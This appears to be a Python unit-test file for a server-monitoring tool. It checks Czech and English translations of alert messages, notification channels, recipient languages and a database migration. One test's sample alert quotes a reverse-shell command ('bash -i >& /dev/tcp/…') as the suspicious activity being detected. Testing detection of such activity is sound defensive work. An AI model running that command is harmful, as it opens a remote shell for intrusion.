"""Srozumitelne texty nalezu (CS/EN), kategorie Udrzba, notifikace v jazyce prijemce."""
import unittest
from unittest import mock

from sentinel import nalezy_text as nt, user_notify, utils


class Texty(unittest.TestCase):
    def test_sluzba_a_disk(self):
        m = "Systemd service 'munge.service' shifted to unexpected state: failed."
        self.assertIn("Služba munge.service je ve stavu „failed“", nt.text(m, "cs"))
        self.assertIn("Service munge.service is in state 'failed'", nt.text(m, "en"))
        d = "Storage target '/home' has exceeded warning capacity threshold. Space Used: 85.0%, Inodes Used: 7.8%."
        self.assertEqual(nt.text(d, "cs"), "Disk /home je zaplněný na 85,0 %.")

    def test_proces_a_prihlaseni(self):
        p = "Suspicious process activity detected: reverse-shell pattern in 'bash' (PID 1): bash -i >& /dev/tcp/x/1 0>&1"
        self.assertTrue(nt.text(p, "cs").startswith("Podezřelý proces: reverse-shell"))
        a = ("Repeated failed logins in the last 60m (50-100 attempts), most from 10.0.0.2 (mgmt.example). "
             "Most tried key: SHA256:abc. Most targeted account: root.")
        self.assertEqual(nt.text(a, "cs"),
                         "Neúspěšná přihlášení za 60 min: 50-100, nejvíc z 10.0.0.2 (mgmt.example), klíč SHA256:abc, cílový účet root.")

    def test_root_vice_relaci(self):
        m = "🟢 [ACTIVE] pts/0 from 10.0.0.4 (since 2026-12-01 08:13) | 🟢 [ACTIVE] pts/1 from 10.0.0.5 (since 2026-12-01 08:14)"
        self.assertEqual(nt.text(m, "cs").count("Root je přihlášený"), 2)

    def test_zmena_souboru_z_parametru(self):
        params = {"files": [{"path": "/home/svc/.ssh/authorized_keys", "added": ["SHA256:xyz (admin@x)"],
                             "removed": [], "changed": [], "mtime": "2026-12-04 17:14 UTC", "logged_in": ["alice"]}]}
        t = nt.text("SSH keys / scheduled jobs changed: ...", "cs", "file_changed", params)
        self.assertIn("přidáno: SHA256:xyz (admin@x)", t)
        self.assertIn("přihlášen: alice", t)
        self.assertIn("Ověřte, že ji udělal správce", t)
        self.assertIn("added: SHA256:xyz", nt.text("x", "en", "file_changed", params))

    def test_neznama_zprava_beze_zmeny(self):
        self.assertEqual(nt.text("Neco uplne jineho.", "cs"), "Neco uplne jineho.")


class KategorieUdrzba(unittest.TestCase):
    def test_kanaly(self):
        self.assertEqual(utils.channel_for_plugin("agent_security_vulnerability_scan"), "maintenance")
        self.assertEqual(utils.channel_for_plugin("agent_ssl_cert_monitor"), "maintenance")
        self.assertEqual(utils.channel_for_plugin("agent_security_suspicious_activity"), "security")
        self.assertEqual(utils.channel_for_plugin("agent_security_root_monitor"), "root")



def _s(**kw):
    return user_notify._normalizuj(dict({"categories": ["security"]}, **kw))


class UdrzbaNotifikace(unittest.TestCase):
    def test_vychozi_souhrn(self):
        s = _s()
        self.assertFalse(user_notify.chce_incident(s, "admin", "maintenance", "low", "h", plugin="agent_security_reboot_required"))
        self.assertTrue(user_notify.chce_do_souhrnu(s, "admin", "maintenance", "low", "h", plugin="agent_security_reboot_required"))

    def test_zapnuta_kategorie_chodi_hned(self):
        s = _s(categories=["security", "maintenance"])
        self.assertTrue(user_notify.chce_incident(s, "admin", "maintenance", "low", "h", plugin="x"))
        self.assertFalse(user_notify.chce_do_souhrnu(s, "admin", "maintenance", "low", "h", plugin="x"))

    def test_zavaznost_a_jazyk(self):
        self.assertEqual(user_notify.odvod_zavaznost("maintenance", None, "INFO"), "low")
        self.assertEqual(_s(lang="en")["lang"], "en")
        self.assertEqual(_s(lang="xx")["lang"], "cs")


class NotifikaceVJazyce(unittest.TestCase):
    def test_kazdy_prijemce_ve_svem_jazyce(self):
        from sentinel import notifier
        odeslano = {}
        fn = lambda kdo: (lambda title, body: odeslano.setdefault(kdo, (title, body)) or True)
        with mock.patch.object(user_notify, "prijemci", return_value=[("eva", "ha", fn("eva")), ("bob", "ha", fn("bob"))]), \
             mock.patch.object(user_notify, "nacti", side_effect=lambda u: {"lang": "en" if u == "bob" else "cs"}), \
             mock.patch.object(user_notify, "do_souhrnu"), \
             mock.patch.object(notifier, "_posli_cili", side_effect=lambda cil, f, t, b, sev: f(t, b)), \
             mock.patch("sentinel.state.get_problem", return_value={}):
            notifier._throttle.clear()
            notifier.notify("K|x", "agent", "node1",
                            "Systemd service 'munge.service' shifted to unexpected state: failed.", severity="medium")
        self.assertIn("Agenti · střední", odeslano["eva"][1])
        self.assertIn("— node1", odeslano["eva"][0])
        self.assertIn("Služba munge.service", odeslano["eva"][1])
        self.assertIn("Agents · medium", odeslano["bob"][1])
        self.assertIn("Service munge.service", odeslano["bob"][1])


if __name__ == "__main__":
    unittest.main()


class MigraceKanalu(unittest.TestCase):
    def test_stare_bezpecnostni_zaznamy_udrzby_se_preradi(self):
        import os, sqlite3, tempfile, threading
        from sentinel import state
        tmp = tempfile.NamedTemporaryFile(suffix=".db", delete=False); tmp.close()
        orig = state.DB_FILE; state.DB_FILE = tmp.name
        try:
            state._local = threading.local(); state.init_db()
            c = sqlite3.connect(tmp.name)
            for k, ch, p in (("A", "SECURITY", "agent_security_vulnerability_scan"), ("B", "security", "agent_security_reboot_required"),
                             ("C", "SECURITY", "agent_security_suspicious_activity")):
                c.execute("INSERT INTO problems (key, channel_type, plugin_name, status) VALUES (?,?,?,'active')", (k, ch, p))
            c.commit(); c.close()
            state.init_db()
            c = sqlite3.connect(tmp.name)
            self.assertEqual(dict(c.execute("SELECT key, channel_type FROM problems").fetchall()),
                             {"A": "MAINTENANCE", "B": "MAINTENANCE", "C": "SECURITY"})
            c.close()
        finally:
            state.DB_FILE = orig; os.unlink(tmp.name)


class DobaCykluAgenta(unittest.TestCase):
    def test_text_a_nazev(self):
        from sentinel import nalezy_text as n
        m = ("Agent check cycle is slower than the limit (150 s); slowest checks: check_a, check_b. "
             "Last cycle 427 s: check_a 380 s, check_b 30 s.")
        self.assertIn("naposledy 427 s", n.text(m, "cs"))
        self.assertIn("nejpomalejší: check_a, check_b", n.text(m, "cs"))
        self.assertEqual(n.nazev("agent_cycle_monitor", "en"), "Agent cycle time")


class RevizeHlaseni(unittest.TestCase):
    """Zpravy z revize 2026-12-05: kazda ma srozumitelnou ceskou vetu."""
    PRIKLADY = {
        "connect to address 10.0.0.5 and port 22: Connection refused": "odmítá spojení",
        "NFS CRITICAL: 0 of 1 mandatory mounts available": "NFS svazků",
        "cn036 drain$ Epilog error": "Slurmu ve stavu drain",
        "HTTP CRITICAL - Invalid HTTP response received from host on port 443: HTTP/1.1 502 Bad Gateway": "chybu 502",
        "Security: Port list changed on host1. Added: 8000,8090": "otevřely nové síťové porty",
        "Systemd service failed: x.service on host1": "selhala služba x.service",
        "Local disk capacity warning on /: 89% used.": "zaplněný na 89 %",
        "System reboot required.": "restart systému",
        "NEW host 192.0.2.9 (192.0.2.9) ports=none": "porty: žádné",
        "Filesystem(s) remounted READ-ONLY (likely failing SD card / disk): /": "jen pro čtení",
        "Systemd subsystem alert! Failed units detected: a.service": "systemctl status a.service",
        "Drive '/dev/sda' reports failing sectors: 2 pending sectors. Back up and replace": "čekajících sektorů",
    }

    def test_vse_prelozene(self):
        from sentinel import nalezy_text as n
        for zprava, cast in self.PRIKLADY.items():
            with self.subTest(zprava):
                self.assertIn(cast, n.text(zprava, "cs"))

    def test_telemetrie_ze_struktury_i_z_klice(self):
        from sentinel import nalezy_text as n
        p = {"category": "Hardware", "metric": "temp.host1", "value": 67, "mean": 58.55, "direction": "↑"}
        self.assertEqual(n.text("x", "cs", "telemetry_anomaly", p),
                         "Teplota na host1 je 67 °C, obvykle kolem 58,5 °C — výrazně víc než běžně. "
                         "Jde o neobvyklý průběh, ne o překročení limitu.")
        stary = n.text("Telemetry anomálie ↑: host1 = 67.00 (průměr 58.55, σ=2.37)", "cs",
                       key="TELEMETRY_ANOMALY|Hardware|temp.host1")
        self.assertTrue(stary.startswith("Teplota na host1 je 67 °C"))
        self.assertEqual(n.metrika("Hardware", "temp.host1")[0], "host1", "stroj, ne kategorie")


class SelhaneJednotky(unittest.TestCase):
    def test_podle_zavaznosti(self):
        from sentinel import nalezy_text as n
        p = {"units": {"high": ["munge.service"], "low": ["dnf-makecache.service"]}}
        self.assertEqual(n.text("x", "cs", "failed_units", p),
                         "Selhané jednotky systemd — vysoké: munge.service; nízké: dnf-makecache.service. "
                         "Příčinu ukáže: systemctl status munge.service")
        self.assertTrue(n.text("x", "en", "failed_units", p).startswith("Failed systemd units — high: munge.service"))
